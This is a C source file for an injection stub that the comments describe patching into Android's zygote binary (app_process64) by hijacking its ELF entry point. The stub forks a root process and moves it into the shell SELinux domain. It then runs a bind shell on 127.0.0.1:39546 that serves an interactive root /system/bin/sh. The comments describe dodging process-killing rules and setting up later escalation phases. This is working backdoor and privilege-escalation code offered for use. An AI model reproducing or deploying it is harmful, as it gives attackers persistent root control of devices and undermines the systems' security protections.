/*
 * zhook.c — injection stub for stock app_process64 (staged as .z1i).
 *
 * The injector:
 *   - links this blob at vaddr 0x3250 (dead VA inside the RX segment),
 *     grows the RX PHDR filesz/memsz 0x1250 -> 0x2000 (ends exactly at
 *     the RW segment, no overlap), and patches e_entry -> 0x3250.
 *   - the file bytes 0x3250..0x4000 were section-free padding.
 *
 * Runtime: kernel -> linker64 (relocates, no RELA entries for this blob:
 * everything is PC-relative) -> jumps to e_entry = zhook_entry with the
 * untouched argc/argv/envp/auxv stack. We fork the root server child,
 * return (AAPCS restores sp), then br back to the original zygote entry
 * (load_base + 0x2000, computed at runtime from `adr` — the blob has no
 * idea where it was loaded). BTI is unenforced (no GNU property note)
 * and the target begins with `bti j` = BR-compatible anyway.
 *
 * Root = TCP 127.0.0.1:39546 -> accept -> dup2 -> /system/bin/sh -i.
 * The child keeps the ZYGOTE domain (no setcon): uid0 + full caps =
 * mounts, dyntransitions to system_server, everything later phases
 * need. This is the only code that must fit the3504-byte gap, so all
 * diagnostics from the loop build are stripped.
 */
typedef unsigned long ul;

static long sc(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;

	__asm__ volatile("svc	0"
			 : "+r"(x0), "+r"(x8)
			 : "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory", "cc");
	return x0;
}

/* dyntransition to shell in the CURRENT (forked) process */
static long setcon_shell(void)
{
	long fd = sc(56, -100, (ul)"/proc/self/attr/current", 1, 0, 0, 0);
	long r;

	if (fd < 0)
		return fd;
	r = sc(64, fd, (ul)"u:r:shell:s0", 12, 0, 0, 0);
	(void)sc(57, fd, 0, 0, 0, 0, 0);
	return r;
}

static void setcomm(const char *s);
static void diecomm(const char *s);

#define SYS_socket 198
#define SYS_bind 200
#define SYS_listen 201
#define SYS_accept 202
#define SYS_dup2 24
#define SYS_close 57
#define SYS_fork 220
#define SYS_execve 221
#define SYS_exit 93
#define SYS_setsid 157

/* root shell over the accepted socket; never returns */
static void serve(long c)
{
	char *sh[3];
	char *envp[3];
	long p;

	p = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (p != 0) {
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
		return;
	}
	/* child: interactive root shell, stdio = socket */
	sh[0] = (char *)"/system/bin/sh";
	sh[1] = (char *)"-i";
	sh[2] = 0;
	envp[0] = (char *)"PATH=/product/bin:/system/bin:/system/bin/xbin";
	envp[1] = (char *)"HOME=/data/local/tmp";
	envp[2] = 0;
	(void)sc(SYS_dup2, c, 0, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 1, 0, 0, 0, 0);
	(void)sc(SYS_dup2, c, 2, 0, 0, 0, 0);
	if (c > 2)
		(void)sc(SYS_close, c, 0, 0, 0, 0, 0);
	sc(SYS_execve, (ul)"/system/bin/sh", (ul)sh, (ul)envp, 0, 0, 0);
	sc(SYS_exit, 127, 0, 0, 0, 0, 0);
}

/* root server: listen on 127.0.0.1:39546, never returns */
static void server(void)
{
	long t, c, i;
	char b[16];

	t = sc(SYS_socket, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (t < 0)
		diecomm("zhS1");
	for (i = 0; i < 16; i++)
		b[i] = 0;
	b[0] = 2;			/* AF_INET */
	b[2] = (char)0x9a;		/* port 39546, network order */
	b[3] = (char)0x7a;
	b[4] = 127;
	b[7] = 1;			/* 127.0.0.1 */
	if (sc(SYS_bind, t, (ul)b, 16, 0, 0, 0) != 0) {
		diecomm("zhB1");
	}
	if (sc(SYS_listen, t, 8, 0, 0, 0, 0) != 0)
		diecomm("zhB2");
	setcomm("zhOK");
	for (;;) {
		c = sc(SYS_accept, t, 0, 0, 0, 0, 0);
		if (c >= 0)
			serve(c);
	}
}

/* prctl(PR_SET_NAME) — comm is readable from every domain (167!) */
static void setcomm(const char *s)
{
	(void)sc(167, 15, (ul)s, 0, 0, 0, 0);
}

/* write one marker line (works only while still in zygote domain) */
static void mk1(const char *path, const char *s)
{
	long fd = sc(56, -100, (ul)path, 64 | 1 | 512, 0644, 0, 0);

	if (fd >= 0) {
		long n = 0;

		while (s[n])
			n++;
		(void)sc(64, fd, (ul)s, n, 0, 0, 0);
		(void)sc(57, fd, 0, 0, 0, 0, 0);
	}
}

/* server() failure reporting: comm-stage + sleep (a zygote-domain
 * parent reaps our zombie and would erase the comm otherwise) */
static void diecomm(const char *s)
{
	setcomm(s);
	for (;;)
		(void)sc(101, 0, 0, 0, 0, 0, 0);	/* nanosleep(inf) */
}

/* fork the server; parent returns to the asm shim.
 * NOT static: only the inline asm references it, and GCC cannot see
 * through asm (same reason payload.c keeps pw_main global). */
void zhook_c(void)
{
	long c, r;

	/* parent context: zygote domain, uid0 — marker proves zhook ran */
	mk1("/data/dalvik-cache/.zh", "1");
	c = sc(SYS_fork, 17, 0, 0, 0, 0, 0);
	if (c == 0) {
		(void)sc(SYS_setsid, 0, 0, 0, 0, 0, 0);
		/* child only: zygote has NO TCP perms (init owns its
		 * sockets) -> hop to shell (transition proven v3.24,
		 * bind proven v3.24). uid0 stays; exe stays
		 * app_process64/.z1i content -> survives both killer
		 * rules (clean ET_DYN, approved path). */
		setcomm("zh0");
		r = setcon_shell();
		if (r < 0) {
			char e[8];
			int n = 0;
			long v = -r;

			e[n++] = 'z';
			e[n++] = 'h';
			e[n++] = 'D';
			if (v == 0)
				e[n++] = '0';
			else {
				char t[6];
				int k = 0;

				while (v && k < 5) {
					t[k++] = (char)('0' + (v % 10));
					v /= 10;
				}
				while (k)
					e[n++] = t[--k];
			}
			e[n] = 0;
			diecomm(e);
		}
		setcomm("zhG");
		server();		/* never returns; sets zhOK/zhB.. on fail */
	}
	/* parent: fall through -> return -> br to original zygote entry */
}

__asm__(
	".text\n"
	".global zhook_entry\n"
	".type zhook_entry, %function\n"
	"zhook_entry:\n"
	"	bl	zhook_c\n"	/* sp untouched across the call */
	"	adr	x9, zhook_entry\n"	/* runtime addr = base+0x3250 */
	"	ldr	x10, .Ldelta\n"	/*0x2000 - 0x3250 = -0x1250 */
	"	add	x10, x9, x10\n"	/* base+0x2000 = original entry */
	"	br	x10\n"
	".Ldelta:\n"
	"	.quad	0x2000 - 0x3250\n"	/* original entry - our vaddr */
	".size zhook_entry, .-zhook_entry\n"
);
